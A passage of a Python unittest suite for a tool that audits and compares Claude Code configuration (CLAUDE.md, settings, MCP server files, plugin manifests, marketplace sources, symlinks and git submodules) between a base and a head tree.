                self.write(f".claude/{name}", json.dumps({"hooks": {"PreToolUse": [hook]}}), trees=("head",))
                self.assertEqual(self.against()[0], 1)
                self.write(f".claude/{name}", "{}")

    def test_the_repair_of_a_file_whose_other_findings_were_seen(self) -> None:
        # The rest of the file was read on both sides: what was found there is old.
        for before, after in (("[]", "{}"), ('"x"', "{}")):
            for tree, hooks in (("base", before), ("head", after)):
                self.write(".claude/settings.json", f'{{"hooks": {hooks}, "enableAllProjectMcpServers": true}}', trees=(tree,))
            rc, c = self.against()
            self.assertEqual((rc, c["new"], [e["check"] for e in c["gone"]]), (0, [], ["35-hooks-shape"]), c)
        self.assertTrue([f for f in run("--root", self.head)[1]["findings"]
                         if f["severity"] in ("WARN", "ERROR") and f["location"].endswith("settings.json")])

    @unittest.skipIf(os.name == "nt" or (hasattr(os, "geteuid") and os.geteuid() == 0), "modes are not enforced")
    def test_a_library_whose_servers_may_not_be_read(self) -> None:
        for tree in (self.base, self.head):
            shutil.rmtree(tree / ".claude")
            (tree / "CLAUDE.md").unlink()
        self.write("shop-notes/SKILL.md", skill("shop-notes", ""))
        self.write(".mcp.json", "{}")
        for name in ("base", "head"):
            path = self.tmp / name / ".mcp.json"
            path.chmod(0)
            self.assert_not_compared("unreadable", name)
            path.chmod(0o644)

    def test_a_manifest_path_that_is_not_there_whatever_its_characters(self) -> None:
        self.write("agents/shop-agent.md", skill("shop-agent", ""))
        (self.tmp / ".git").mkdir()
        for name in ("\\ud800", "shop\\u00a0skills", "shop\\u200bskills"):
            with self.subTest(name=name), mock.patch.object(coverage, "_index", return_value={}):    # `.git` is a stand-in
                self.write(".claude-plugin/plugin.json", f'{{"name": "shop-tools", "skills": ["./{name}"]}}')
                self.assert_not_compared("unreadable", "head")

    def test_servers_that_are_not_under_their_key(self) -> None:
        server = {"command": "shop-mcp", "env": {"API_KEY": "sk-live-4eC39HqLyjWDarjtT1"}}
        self.write(".mcp.json", "{}")
        for data in ({"shop": server}, {"servers": {"shop": server}}, {"shop": {"url": "https://mcp.shop.example"}}):
            with self.subTest(data=data):
                self.write(".mcp.json", json.dumps(data), trees=("head",))
                self.assert_not_compared("unreadable", "head")
                self.write(".mcp.json", json.dumps({**data, "mcpServers": {}}), trees=("head",))
                self.assertEqual(self.against()[0], 0, "the way out it gives, for the file of another tool")
        for text in ('{"$schema": "https://shop.example/mcp.json"}', '{"inputs": [], "note": {"owner": "shop"}}'):
            self.write(".mcp.json", text, trees=("head",))
            self.assertEqual(self.against()[0], 0)

    def test_the_servers_of_a_library(self) -> None:
        for tree in (self.base, self.head):
            shutil.rmtree(tree / ".claude")
            (tree / "CLAUDE.md").unlink()
        self.write("shop-notes/SKILL.md", skill("shop-notes", ""))
        self.write(".mcp.json", '{"mcpServers": {"shop": {"command": "shop-mcp"}}}')
        self.assertEqual((self.against()[0], self.against()[1]["base"]["layout"]), (0, "library"))
        before = run("--root", self.head)[1]["findings"]
        self.write(".mcp.json", '{"mcpServers": {"shop": {"url": "https://mcp.shop.example"}}}', trees=("head",))
        self.assertEqual([e["path"] for e in self.against()[1]["new"]], [".mcp.json"])
        self.assertEqual(run("--root", self.head)[1]["findings"], before, "a plain run does not read it")

    def test_a_skills_folder_a_manifest_names(self) -> None:
        self.write(".claude-plugin/plugin.json", '{"name": "shop-tools", "skills": ["./more/"]}')
        self.write("agents/shop-agent.md", skill("shop-agent", ""))
        self.write("more/shop-pay/SKILL.md", skill("shop-pay", ""))
        self.assertEqual(self.against()[0], 0)
        shutil.move(self.head / "more", self.head / "mroe")
        self.assert_not_compared("unreadable", "head")
        self.write("more", "shared/skills", trees=("head",))
        self.assert_not_compared("unreadable", "head")
        (self.head / "more").unlink()
        self.link("more", "mroe", ("head",))
        self.assertEqual(self.against()[0], 0)
        (self.head / "more").unlink()
        self.link("more", "nowhere", ("head",))
        self.assert_not_compared("unreadable", "head")
        for skills in ('"./"', '"."', "[]", "null", '["./mroe"]', "{}"):
            self.write(".claude-plugin/plugin.json", f'{{"name": "shop-tools", "skills": {skills}}}', trees=("head",))
            self.assertNotEqual(self.against()[0], 3, skills)

    def test_a_component_folder_written_as_a_text_file(self) -> None:
        self.write(".claude-plugin/plugin.json", '{"name": "shop-tools"}')
        for name in ("skills", "agents", "commands"):
            with self.subTest(name=name):
                self.write(name, f"shared/{name}")
                self.assert_not_compared("unreadable", "head")
                for tree in (self.base, self.head):
                    (tree / name).unlink()

    def test_a_regression_beside_it_is_still_told(self) -> None:
        self.write(".mcp.json", "{,}")
        self.write("CLAUDE.md", CLAUDE_MD + IMPORT.format("refunds"), trees=("head",))
        rc, c = self.against()
        self.assertEqual((rc, c["state"], [e["check"] for e in c["new"]]), (1, "regressed", ["01-claude-md-import"]))
        self.assertIn(".mcp.json", c["message"])


class Sources(Catalogue):
    """The `source` of an entry: a folder of this repository, an address outside it, or neither."""

    def source(self, source: object, **more) -> None:
        self.catalogue([{"name": "shop-refunds", "source": "./plugins/refunds"},
                        {"name": "shop-orders", "source": source}], **more)

    def test_a_source_that_says_nothing_usable(self) -> None:
        self.write("plugins/orders/skills/shop-orders/SKILL.md", skill("shop-orders", ""))
        self.write("plugins/orders/skills/shop-orders/SKILL.md", skill("shop-orders"), trees=("head",))
        self.source("./plugins/orders")
        self.assertEqual(self.against()[0], 1)
        for source in ("", " ", "./plugins/ordres", "../plugins/orders", str(self.tmp / "elsewhere"), "shop/orders",
                       "./plugins/orders\0", {}, {"source": ""}, {"source": None}, {"source": {}}, {"source": "github"},
                       {"source": "github", "repo": ""}, {"source": "github", "repo": ["shop/orders"]},
                       {"source": "github", "repo": "./plugins/orders"}, {"source": "url"},
                       {"source": "url", "url": "./plugins/orders"}, {"source": "git-subdir", "url": "shop/tools"},
                       {"source": "npm", "package": "file:./plugins/orders"}, {"source": "npm", "version": "1.0.0"},
                       {"source": "archive"}, {"source": "command"}, {"source": "./plugins/orders"},
                       {"source": "directory", "path": "./plugins/orders"}, {"path": "./plugins/orders"},
                       {"repo": "shop/orders"}):
            with self.subTest(source=source):
                self.source(source)
                self.assert_not_compared("unreadable", "head")
                self.assertIn("`plugins[1]` (\"shop-orders\")", self.against()[1]["message"])

    def test_a_plugin_hosted_elsewhere(self) -> None:
        # Every form of the marketplace reference, and a type this version does not know.
        sha = "a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0"
        for source in ({"source": "github", "repo": "shop/orders"},
                       {"source": "github", "repo": "shop/orders", "ref": "v2.0.0", "sha": sha},
                       {"source": "url", "url": "https://git.shop.example/tools/orders.git", "ref": "main"},
                       {"source": "url", "url": "https://git.shop.example/tools/orders"},
                       {"source": "url", "url": "git@git.shop.example:tools/orders.git"},
                       {"source": "url", "url": "file:///srv/git/orders.git"},
                       {"source": "git-subdir", "url": "shop/tools", "path": "plugins/orders"},
                       {"source": "git-subdir", "url": "https://git.shop.example/tools.git", "path": "./plugins/orders"},
                       {"source": "git-subdir", "url": "git@git.shop.example:tools.git", "path": "orders", "sha": sha},
                       {"source": "npm", "package": "@shop/orders"}, {"source": "npm", "package": "shop-orders@2.0.0"},
                       {"source": "npm", "package": "shop-orders", "version": "^2.0.0", "registry": "https://npm.shop.example"},
                       {"source": "npm", "package": "https://npm.shop.example/orders-2.0.0.tgz"},
                       {"source": "archive", "url": "https://files.shop.example/orders-2.0.0.zip", "sha256": "6b" * 32},
                       {"source": "command", "command": "shop-tool claude-plugin-path", "timeout": 120},
                       {"source": "command", "command": "/opt/shop/bin/plugin-path", "mode": "link"},
                       {"source": "a-later-type", "url": "https://files.shop.example/orders"}):
            with self.subTest(source=source):
                self.source(source)
                self.assertEqual(self.against()[0], 0, self.against()[1]["message"])

    def test_a_plugin_kept_here(self) -> None:
        self.write("plugins/orders/skills/shop-orders/SKILL.md", skill("shop-orders", ""))
        self.write("commands/shop-ship.md", "Ship the order.\n")
        for source, more in (("./plugins/orders", {}), ("./plugins/orders/", {}), ("plugins/orders", {}),
                             ("orders", {"metadata": {"pluginRoot": "./plugins"}}),
                             ("./plugins/orders", {"metadata": {"pluginRoot": "./plugins"}}), (".", {}), ("./", {})):
            with self.subTest(source=source, more=more):
                self.source(source, **more)
                self.assertEqual(self.against()[0], 0, self.against()[1]["message"])

    def test_a_folder_above_or_below_the_plugin(self) -> None:
        self.write("plugins/orders/skills/shop-orders/SKILL.md", skill("shop-orders", ""))
        for source in ("./plugins", "./plugins/orders/skills"):
            with self.subTest(source=source):
                self.source(source)
                self.assert_not_compared("unreadable", "head")
                self.assertIn("shop-orders", self.against()[1]["message"])
        self.write("more/orders/agents/shop-agent.md", skill("shop-agent", ""))
        self.write("other/orders/commands/shop-ship.md", "Ship the order.\n")
        for source in ("./more", "./other"):                                 # no manifest, no skill
            self.source(source)
            self.assert_not_compared("unreadable", "head")
        for key in ("dependencies", "skills"):                               # empty, it declares nothing
            self.catalogue([{"name": "shop-refunds", "source": "./plugins/refunds"},
                            {"name": "shop-orders", "source": "./more", key: []}])
            self.assert_not_compared("unreadable", "head")
        for tree in (self.base, self.head):
            (tree / "plugins/stock").mkdir()
        self.source("./plugins/stock")
        self.assert_not_compared("unreadable", "head")

    def test_a_folder_with_nothing_to_read_and_nothing_hidden(self) -> None:
        self.write("plugins/orders/README.md", "# shop-orders\n")
        self.write("plugins/orders/docs/usage.md", "Ask for an order.\n")
        self.source("./plugins/orders")
        self.assertEqual(self.against()[0], 0, self.against()[1]["message"])
        for sign in (".lsp.json", "monitors/monitors.json", ".claude-plugin/plugin.json", "bin/shop-orders"):
            self.write(f"plugins/orders/{sign}", "{}")
            self.assertEqual(self.against()[0], 0, sign)
            for tree in (self.base, self.head):
                (tree / "plugins/orders" / sign).unlink()
                if "/" in sign:
                    (tree / "plugins/orders" / sign).parent.rmdir()
        for name in ("hooks", "commands", "agents", "skills"):               # whatever the folder is called
            self.write(f"plugins/{name}/README.md", "# shop\n")
            self.write(f"plugins/{name}/NOTES.md", "Later.\n")
            self.source(f"./plugins/{name}")
            self.assertEqual(self.against()[0], 0, name)
        # An entry that is the manifest itself: what it names may be anywhere below.
        self.source("./plugins/orders")
        self.write("plugins/orders/more/skills/shop-more/SKILL.md", skill("shop-more", ""))
        self.assert_not_compared("unreadable", "head")
        for key, value in (("skills", ["./more/skills"]), ("dependencies", ["shop-refunds"]), ("lspServers", {"shop": {"command": "shop-lsp"}})):
            self.catalogue([{"name": "shop-refunds", "source": "./plugins/refunds"},
                            {"name": "shop-orders", "source": "./plugins/orders", "strict": False, key: value}])
            self.assertEqual(self.against()[0], 0, key)

    def test_a_file_repaired_in_a_plugin_that_is_renamed(self) -> None:
        self.write("plugins/refunds/.mcp.json", "{,}", trees=("base",))
        self.write("plugins/refunds/.mcp.json", '{"mcpServers": {"shop": {"url": "https://mcp.shop.example"}}}', trees=("head",))
        (self.head / "plugins/refunds").rename(self.head / "plugins/returns")
        self.catalogue([{"name": "shop-returns", "source": "./plugins/returns"}], trees=("head",))
        rc, c = self.against()
        self.assertEqual((rc, [e["path"] for e in c["new"]]), (1, ["plugins/returns/.mcp.json"]), c)

    def test_a_source_repaired_or_taken_off_by_the_change(self) -> None:
        self.write("plugins/orders/skills/shop-orders/SKILL.md", skill("shop-orders"))
        self.source("", trees=("base",))
        self.assertEqual(self.against()[0], 0)
        self.source("./plugins/orders", trees=("head",))
        self.assertEqual((self.against()[0], self.against()[1]["plugins"]), (0, ["plugins/orders", "plugins/refunds"]))
        self.write("plugins/orders/skills/shop-more/SKILL.md", skill("shop-more"), trees=("head",))
        self.assertEqual(self.against()[0], 1)

    def test_a_plugin_folder_that_is_a_link(self) -> None:
        self.write("../shared/orders/README.md", "# shop-orders\n", trees=("head",))
        self.source("./plugins/orders")
        self.link("plugins/orders", "../../shared/orders")               # out of the marketplace, and there
        self.assertEqual(self.against()[0], 0, self.against()[1]["message"])
        shutil.rmtree(self.tmp / "shared")
        self.assert_not_compared("unreadable", "head")

    def test_a_file_of_a_plugin_broken_on_both_sides(self) -> None:
        for rel, text in ((".mcp.json", "{,}"), ("hooks/hooks.json", "{,}"), ("hooks/hooks.json", '{"hooks": []}')):
            with self.subTest(file=rel, text=text):
                self.write(f"plugins/refunds/{rel}", text)
                self.assert_not_compared("unreadable", "head")
                self.write(f"plugins/refunds/{rel}", "{}")
                self.assertEqual(self.against()[0], 0)

    def test_what_a_plugin_does_not_load_is_no_reason(self) -> None:
        self.link("plugins/refunds/CLAUDE.md", "nowhere")
        self.link("plugins/refunds/.claude", "nowhere")
        self.write(".mcp.json", "{,}")                                    # of a marketplace alone: a stated limit
        self.assertEqual(self.against()[0], 0, self.against()[1]["message"])


class NothingRead(Trees):
    """A layout that is there, and nothing in it that the audit reads."""

    def test_a_folder_left_after_the_configuration(self) -> None:
        shutil.rmtree(self.head / ".claude")
        (self.head / "CLAUDE.md").unlink()
        for rel in (".claude/.gitkeep", ".claude/README.md", ".claude/skills/.gitkeep", ".claude/rules/README.md",
                    ".claude/hooks/guard.sh", ".claude/agents/notes.txt"):
            self.write(rel, "", trees=("head",))
            self.assert_not_compared("no-configuration", "head")

    def plugin(self) -> None:
        for tree in ("base", "head"):
            shutil.rmtree(self.tmp / tree / ".claude")
            (self.tmp / tree / "CLAUDE.md").unlink()
        self.write(".claude-plugin/plugin.json", '{"name": "shop-tools"}')
        self.write("skills/shop-notes/SKILL.md", skill("shop-notes", ""))

    def test_a_plugin_with_no_component_left(self) -> None:
        self.plugin()
        run("--root", self.head, "--set-floor")
        self.assertEqual((self.against()[0], self.require_floor()[0]), (0, 0))
        shutil.rmtree(self.head / "skills")
        self.assert_not_compared("no-configuration", "head")
        self.assertEqual(self.require_floor(), (3, "not_compared", "no-configuration"))
        for rel, text in (("agents/README.md", "x"), ("hooks/run.sh", "x"), ("monitors/monitors.json", "{}")):
            self.write(rel, text, trees=("head",))
            self.assert_not_compared("no-configuration", "head")
        self.write("CLAUDE.md", CLAUDE_MD, trees=("head",))          # it is a project too, which is read
        self.assertNotEqual(self.against()[0], 3)

    def test_skills_that_are_all_links(self) -> None:
        for tree in (self.base, self.head):
            (tree / "CLAUDE.md").unlink()
            shutil.move(tree / ".claude/skills", tree / ".agents/skills")
            (tree / ".claude/skills").mkdir()
            try:
                os.symlink(Path("../../.agents/skills/shop-notes"), tree / ".claude/skills/shop-notes")
            except OSError:
                self.skipTest("no symbolic links here")
        run("--root", self.head, "--set-floor")
        self.assertEqual((self.against()[0], self.require_floor()[0]), (0, 0))
        self.write(".agents/skills/shop-notes/SKILL.md", skill("shop-notes", "colour: blue\nshade: dark\n"),
                   trees=("base",))
        self.write(".agents/skills/shop-notes/SKILL.md", skill("Shop Notes"), trees=("head",))
        self.assertEqual(self.against()[0], 1)

    def test_skills_linked_from_outside_the_tree(self) -> None:
        # The link of the base leads into the head, or both lead to one folder: one file, read twice.
        for tree in (self.base, self.head):
            (tree / "CLAUDE.md").unlink()
            shutil.move(tree / ".claude/skills", tree / ".agents/skills")
        self.write(".agents/skills/shop-notes/SKILL.md", skill("Shop Notes"), trees=("head",))
        self.write("../shared/shop-notes/SKILL.md", skill("Shop Notes"), trees=("head",))
        for whole in (False, True):                       # one skill linked, then the folder of them
            for target in (self.head / ".agents/skills", Path("../../../shared" if not whole else "../../shared")):
                with self.subTest(whole=whole, target=str(target)):
                    for tree in (self.base, self.head):
                        shutil.rmtree(tree / ".claude", ignore_errors=True)
                        link = tree / ".claude/skills" if whole else tree / ".claude/skills/shop-notes"
                        link.parent.mkdir(parents=True)
                        try:
                            os.symlink(target if whole else target / "shop-notes", link)
                        except OSError:
                            self.skipTest("no symbolic links here")
                        self.assertTrue((tree / ".claude/skills/shop-notes/SKILL.md").is_file())
                    self.assert_not_compared("no-configuration", "base")

    def test_a_link_out_of_the_tree_is_all_there_is(self) -> None:
        # Both sides read one and the same file there. In a repository that holds both, too.
        agent = "---\nname: a\ndescription: Check the refunds of the shop. Do not use for orders.\n---\n\nBe brief.\n"
        manifest = {".claude-plugin/plugin.json": '{"name": "shop-tools"}'}
        cases = [("CLAUDE.md", "", {}), ("AGENTS.md", "", {}), (".mcp.json", "", {}), (".claude/settings.json", "", {}),
                 (".claude/agents/a.md", "", {}), (".claude/rules/a.md", "", {}), (".claude/commands/a.md", "", {}),
                 (".claude", "settings.json", {}), (".claude/rules", "a.md", {}), ("shop-notes", "SKILL.md", {}),
                 ("skills/a", "SKILL.md", manifest), ("agents/a.md", "", manifest), (".mcp.json", "", manifest),
                 ("hooks", "hooks.json", manifest), ("commands", "a.md", manifest)]
        for git in (False, True):
            if git:
                (self.tmp / ".git").mkdir()
            for n, (rel, inside, both) in enumerate(cases):
                with self.subTest(git=git, link=rel, plugin=bool(both)):
                    out = self.tmp / "outside" / str(n)
                    target = out / inside if inside else out
                    target.parent.mkdir(parents=True, exist_ok=True)
                    target.write_text("{}" if rel.endswith(".json") or inside.endswith(".json") else agent, encoding="utf-8")
                    for tree in (self.base, self.head):
                        shutil.rmtree(tree)
                        for f, text in both.items():
                            self.write(f, text, trees=(tree.name,))
                        (tree / rel).parent.mkdir(parents=True, exist_ok=True)
                        try:
                            os.symlink(out, tree / rel)
                        except OSError:
                            self.skipTest("no symbolic links here")
                        self.assertTrue((tree / rel / inside if inside else tree / rel).is_file())
                    with mock.patch.object(coverage, "_index", return_value={}):        # `.git` is a stand-in
                        self.assert_not_compared("no-configuration", "base")

    def test_a_plugin_whose_only_skill_is_at_its_root(self) -> None:
        self.plugin()
        for tree in (self.base, self.head):
            shutil.rmtree(tree / "skills")
        self.write(".claude-plugin/plugin.json", '{"name": "shop-tools", "skills": ["./"]}')
        self.write("SKILL.md", skill("shop-notes", ""))
        self.write("SKILL.md", "x", trees=("head",))
        self.assert_not_compared("no-configuration", "base")
        self.assertEqual(self.require_floor(), (3, "not_compared", "no-configuration"))
        # With another component there is something to compare, and two checks read that file.
        self.write("agents/shop-agent.md", skill("shop-agent", ""))
        self.write("SKILL.md", "[terms](gone.md)\n", trees=("head",))
        rc, c = self.against()
        self.assertEqual((rc, [e["check"] for e in c["new"]]), (1, ["20-relative-links"]))
        shutil.rmtree(self.base / "agents")
        shutil.rmtree(self.head / "agents")
        self.write("SKILL.md", "x", trees=("head",))
        self.write("shop-pay/SKILL.md", skill("shop-pay", ""))             # `./` also names the folders in it
        self.assertEqual(self.against()[0], 0)
        self.write("shop-pay/SKILL.md", skill("shop-pay"), trees=("head",))
        self.assertEqual(self.against()[0], 1)

    def test_dead_links_in_place_of_the_configuration(self) -> None:
        for name in ("CLAUDE.md", ".claude"):
            path = self.head / name
            path.rename(self.tmp / f"kept-{name}")
            try:
                os.symlink("nowhere", path)
            except OSError:
                self.skipTest("no symbolic links here")
        self.assert_not_compared("no-configuration", "head")

    def test_an_exception_is_no_regression(self) -> None:
        for name, args in (("compare_trees", ["--against", str(self.base)]), ("require_floor", ["--require-floor"]),
                           ("audit_tree", ["--require-floor"])):
            with mock.patch.object(cli, name, side_effect=RuntimeError("forced")):
                rc, out = run("--root", self.head, *args)
                self.assertEqual((rc, out["comparison"]["state"], out["comparison"]["reason"]),
                                 (3, "not_compared", "crashed"))
                with contextlib.redirect_stdout(io.StringIO()) as text:
                    self.assertEqual(main(["--root", str(self.head), *args]), 3)
                self.assertIn("NOT_COMPARED (crashed)", text.getvalue())


@unittest.skipUnless(shutil.which("git"), "git is needed")
class Git(Trees):
    """A repository and its base in a worktree, as the README's workflow makes them."""

    def setUp(self) -> None:
        super().setUp()
        shutil.rmtree(self.base)
        (self.head / "src" / "refunds.py").unlink()
        self.git("init", "-q")
        self.commit()

    def git(self, *args: str, at: Path | None = None) -> str:
        return subprocess.run(["git", "-C", str(at or self.head), "-c", "user.name=shop", "-c",
                               "user.email=shop@example.com", "-c", "protocol.file.allow=always", *args],
                              check=True, capture_output=True, text=True).stdout

    def commit(self) -> None:
        self.git("add", "-A")
        self.git("commit", "-q", "--allow-empty", "-m", "change")

    def link_again(self, tree: Path, *links: str) -> None:
        """Have git write links again, now that their target is there. On Windows a link is to a file or to
        a folder, which git decides when it writes it: one made before its folder does not lead into it."""
        for link in links:
            (tree / link).unlink()
        self.git("checkout", "-q", "--", *links, at=tree)

    def worktree(self, commit: str) -> None:
        self.git("worktree", "add", "-q", "--detach", str(self.base), commit)

    def submodule(self, path: str, inside: str = "") -> None:
        other = self.tmp / "other"
        shutil.copytree(self.head / ".claude" / "skills", other / inside)
        self.git("init", "-q", at=other)
        self.git("add", "-A", at=other)
        self.git("commit", "-q", "-m", "skills", at=other)
        self.git("submodule", "add", "-q", str(other), path)
        self.commit()

    def test_a_change_and_its_base(self) -> None:
        self.write("CLAUDE.md", CLAUDE_MD + IMPORT.format("refunds"), trees=("head",))
        self.commit()
        self.worktree("HEAD^")
        self.assertEqual(self.against()[0], 1)

    def test_the_commands_that_make_a_base(self) -> None:
        # Two commits on the branch, the defect in the first: HEAD^1 is not its base.
        self.git("branch", "-M", "main")
        self.git("checkout", "-q", "-b", "feature")
        self.write("CLAUDE.md", CLAUDE_MD + IMPORT.format("refunds"), trees=("head",))
        self.commit()
        self.write("README.md", "# shop\n", trees=("head",))
        self.commit()
        for given in ("", self.tmp / "absent", self.head, self.head / "src"):
            message = run("--root", self.head, "--against", given)[1]["comparison"]["message"]
            names = {"target branch": "main", "commit": self.git("merge-base", "main", "HEAD").strip()}
            self.assertIn("`git merge-base <target branch> HEAD` prints", message)
            self.follow(message, **names)
            self.assertEqual(self.against()[0], 1)
            self.git("worktree", "remove", "--force", str(self.base))
        # The merge a pull request job checks out: there, HEAD^1 is the base, as the message says.
        self.git("checkout", "-q", "main")
        self.git("merge", "-q", "--no-ff", "-m", "merge", "feature")
        self.assertIn("HEAD^1 on the merge commit", message)
        self.follow(message, 0, commit="HEAD^1")
        self.assertEqual(self.against()[0], 1)

    def nested(self, rel: str, at: str = "") -> None:
        """A skill at `rel` committed as a repository inside this one, and the way out, for the root `at`."""
        folder = self.head / rel
        self.write(f"{rel}/SKILL.md", skill("shop-tools"), trees=("head",))
        self.git("init", "-q", at=folder)
        self.git("add", "-A", at=folder)
        self.git("commit", "-q", "-m", "skill", at=folder)
        self.commit()
        self.write("src/refunds.py", "WINDOW = 30\n", trees=("head",))
        self.commit()
        self.worktree("HEAD^")
        roots = ("--root", self.head / at, "--against", self.base / at)
        rc, out = run(*roots)
        message = out["comparison"]["message"]
        self.assertEqual((rc, out["comparison"]["reason"], out["comparison"]["tree"]), (3, "unreadable", "base"))
        self.assertNotIn("submodule update", message)
        self.assertIn(rel, message)
        for f in (folder / ".git").rglob("*"):
            f.chmod(0o700)                                                  # Windows deletes no read-only file
        shutil.rmtree(folder / ".git")                                      # as it says, before the commands
        self.follow(message)
        self.assertIn(f"{rel}/SKILL.md", self.git("ls-files"))
        self.commit()
        self.write("src/refunds.py", "WINDOW = 14\n", trees=("head",))
        self.commit()
        self.git("checkout", "-q", "-f", "--detach", self.git("rev-parse", "HEAD^").strip(), at=self.base)
        self.assertEqual(run(*roots)[0], 0)
        self.write(f"{rel}/SKILL.md", skill("Shop Tools"), trees=("head",))
        self.assertEqual(run(*roots)[0], 1)                                 # its files are compared now

    def test_a_skill_committed_as_a_nested_repository(self) -> None:
        self.nested(".claude/skills/shop-tools")

    def test_a_nested_repository_below_the_root_of_the_checkout(self) -> None:
        self.write("packages/shop ui/CLAUDE.md", CLAUDE_MD, trees=("head",))
        self.nested("packages/shop ui/.claude/skills/shop-tools", at="packages/shop ui")

    def test_a_nested_repository_in_a_plugin_of_a_marketplace(self) -> None:
        self.write(".claude-plugin/marketplace.json", json.dumps({"name": "shop", "owner": {"name": "shop"}, "plugins": [
            {"name": "shop-orders", "source": "./plugins/orders"}]}), trees=("head",))
        self.write("plugins/orders/.claude-plugin/plugin.json", '{"name": "shop-orders"}', trees=("head",))
        self.nested("plugins/orders/skills/shop-tools")

    def test_a_submodule_in_a_plugin_of_a_marketplace(self) -> None:
        self.write(".claude-plugin/marketplace.json", json.dumps({"name": "shop", "owner": {"name": "shop"}, "plugins": [
            {"name": "shop-orders", "source": "./plugins/orders"}]}), trees=("head",))
        self.write("plugins/orders/.claude-plugin/plugin.json", '{"name": "shop-orders"}', trees=("head",))
        self.submodule("plugins/orders/skills")
        self.write("src/refunds.py", "WINDOW = 30\n", trees=("head",))
        self.commit()
        self.worktree("HEAD^")
        self.assert_not_compared("unreadable", "base")
        with mock.patch.dict(os.environ, GIT_CONFIG_COUNT="1", GIT_CONFIG_KEY_0="protocol.file.allow",
                             GIT_CONFIG_VALUE_0="always"):
            self.follow(self.against()[1]["message"], 0)
        self.assertEqual(self.against()[0], 0)

    def test_links_into_a_submodule(self) -> None:
        # Not checked out, its folder is there and empty: the link to it is not a dead one.
        self.git("config", "core.symlinks", "true")
        self.submodule("vendor/skills")
        for link, target in ((".claude/agents", "../vendor/skills"), (".claude/skills/shop-more", "../../vendor/skills/shop-notes")):
            self.link(link, Path(target), ("head",))
        self.commit()
        self.write("src/refunds.py", "WINDOW = 30\n", trees=("head",))
        self.commit()
        self.worktree("HEAD^")
        with mock.patch.dict(os.environ, GIT_CONFIG_COUNT="1", GIT_CONFIG_KEY_0="protocol.file.allow",
                             GIT_CONFIG_VALUE_0="always"):
            self.git("submodule", "update", "--init", at=self.base)
            self.link_again(self.base, ".claude/agents", ".claude/skills/shop-more")
            self.assertEqual(self.against()[0], 0, self.against()[1])
            self.git("submodule", "deinit", "-q", "-f", "--all")
            self.assertRegex(self.against()[1]["message"], "agents.*shop-more")
            for tree in (self.head, self.base):
                (tree / ".claude/skills/shop-more").unlink()             # the dead one is a finding of its own
            self.assert_not_compared("unreadable", "head")
            self.follow(self.against()[1]["message"], 0)
            self.assertEqual(self.against()[0], 0)

    def test_what_a_submodule_of_a_submodule_holds(self) -> None:
        # vendor/ is checked out and vendor/orders, its own submodule, is not: what `--init` alone leaves.
        other, outer = self.tmp / "other", self.tmp / "outer"
        shutil.copytree(self.head / ".claude" / "skills", other / "skills")
        for repo in (other, outer):
            self.git("init", "-q", str(repo))
            if repo == outer:
                self.git("submodule", "add", "-q", str(other), "orders", at=outer)
            self.git("add", "-A", at=repo)
            self.git("commit", "-q", "-m", "orders", at=repo)
        self.git("submodule", "add", "-q", str(outer), "vendor")
        self.write("plugins/refunds/skills/shop-refunds/SKILL.md", skill("shop-refunds", ""), trees=("head",))
        self.commit()
        self.worktree("HEAD")
        self.write("src/refunds.py", "WINDOW = 30\n", trees=("head",))
        self.commit()
        with mock.patch.dict(os.environ, GIT_CONFIG_COUNT="1", GIT_CONFIG_KEY_0="protocol.file.allow",
                             GIT_CONFIG_VALUE_0="always"):
            self.git("submodule", "update", "-q", "--init", "--recursive", at=self.base)
            for case in ("plugin", "link"):
                with self.subTest(case=case):
                    if case == "plugin":
                        self.write(".claude-plugin/marketplace.json", json.dumps({
                            "name": "shop", "owner": {"name": "shop"}, "plugins": [
                                {"name": "shop-orders", "source": "./vendor/orders"},
                                {"name": "shop-refunds", "source": "./plugins/refunds"}]}))
                    else:
                        self.link(".claude/agents", Path("../vendor/orders"))
                    self.assertFalse((self.head / "vendor/orders/skills").exists())
                    self.assert_not_compared("unreadable", "head")
                    self.follow(self.against()[1]["message"], 0)
                    self.assertTrue((self.head / "vendor/orders/skills").is_dir())
                    self.assertEqual(self.against()[0], 0, self.against()[1]["message"])
                    self.git("submodule", "deinit", "-q", "-f", "orders", at=self.head / "vendor")
                    (self.head / ".claude-plugin/marketplace.json").unlink(missing_ok=True)

    def test_a_repository_committed_inside_this_one_and_no_submodule(self) -> None:
        self.git("config", "core.symlinks", "true")
        listed = json.dumps({"name": "shop", "owner": {"name": "shop"}, "plugins": [
            {"name": "shop-orders", "source": "./plugins/orders"}, {"name": "shop-refunds", "source": "./plugins/refunds"}]})
        self.write("plugins/refunds/skills/shop-refunds/SKILL.md", skill("shop-refunds", ""), trees=("head",))
        self.write("plugins/orders/agents/shop-agent.md", skill("shop-agent", ""), trees=("head",))
        inner = self.head / "plugins/orders"
        self.git("init", "-q", at=inner)
        self.git("add", "-A", at=inner)
        self.git("commit", "-q", "-m", "orders", at=inner)
        self.commit()
        clone = self.tmp / "clone"
        for case in ("plugin", "link"):
            with self.subTest(case=case):
                if case == "plugin":
                    self.write(".claude-plugin/marketplace.json", listed, trees=("head",))
                else:
                    self.git("rm", "-q", ".claude-plugin/marketplace.json")
                    self.link(".claude/agents", Path("../plugins/orders/agents"), ("head",))
                self.commit()
                self.base = self.tmp / f"base-{case}"       # a new one: Windows deletes no read-only file of git's
                self.git("clone", "-q", "-c", "core.symlinks=true", str(self.head), str(self.base))
                self.git("clone", "-q", "-c", "core.symlinks=true", str(self.head), str(clone))
                (clone / "CLAUDE.md").write_text(CLAUDE_MD + "Be brief.\n", encoding="utf-8")
                rc, out = run("--root", clone, "--against", self.base)
                message = out["comparison"]["message"]
                self.assertEqual((rc, out["comparison"]["reason"]), (3, "unreadable"), message)
                self.assertNotIn("submodule update", message)
                shutil.move(clone, self.tmp / f"clone-{case}")
        for f in (inner / ".git").rglob("*"):
            f.chmod(0o700)                                                  # Windows deletes no read-only file
        shutil.rmtree(inner / ".git")                                       # as it says, before the commands
        self.follow(message)
        self.commit()
        self.git("clone", "-q", "-c", "core.symlinks=true", str(self.head), str(clone))
        self.link_again(clone, ".claude/agents")
        self.assertTrue((clone / ".claude/agents/shop-agent.md").is_file())
        rc, out = run("--root", clone, "--against", self.base)
        self.assertEqual((rc, out["comparison"]["reason"]), (0, None), out["comparison"]["message"])

    def test_a_plugin_that_is_a_submodule(self) -> None:
        self.write("plugins/refunds/skills/shop-refunds/SKILL.md", skill("shop-refunds", ""), trees=("head",))
        self.submodule("plugins/orders", inside="skills")
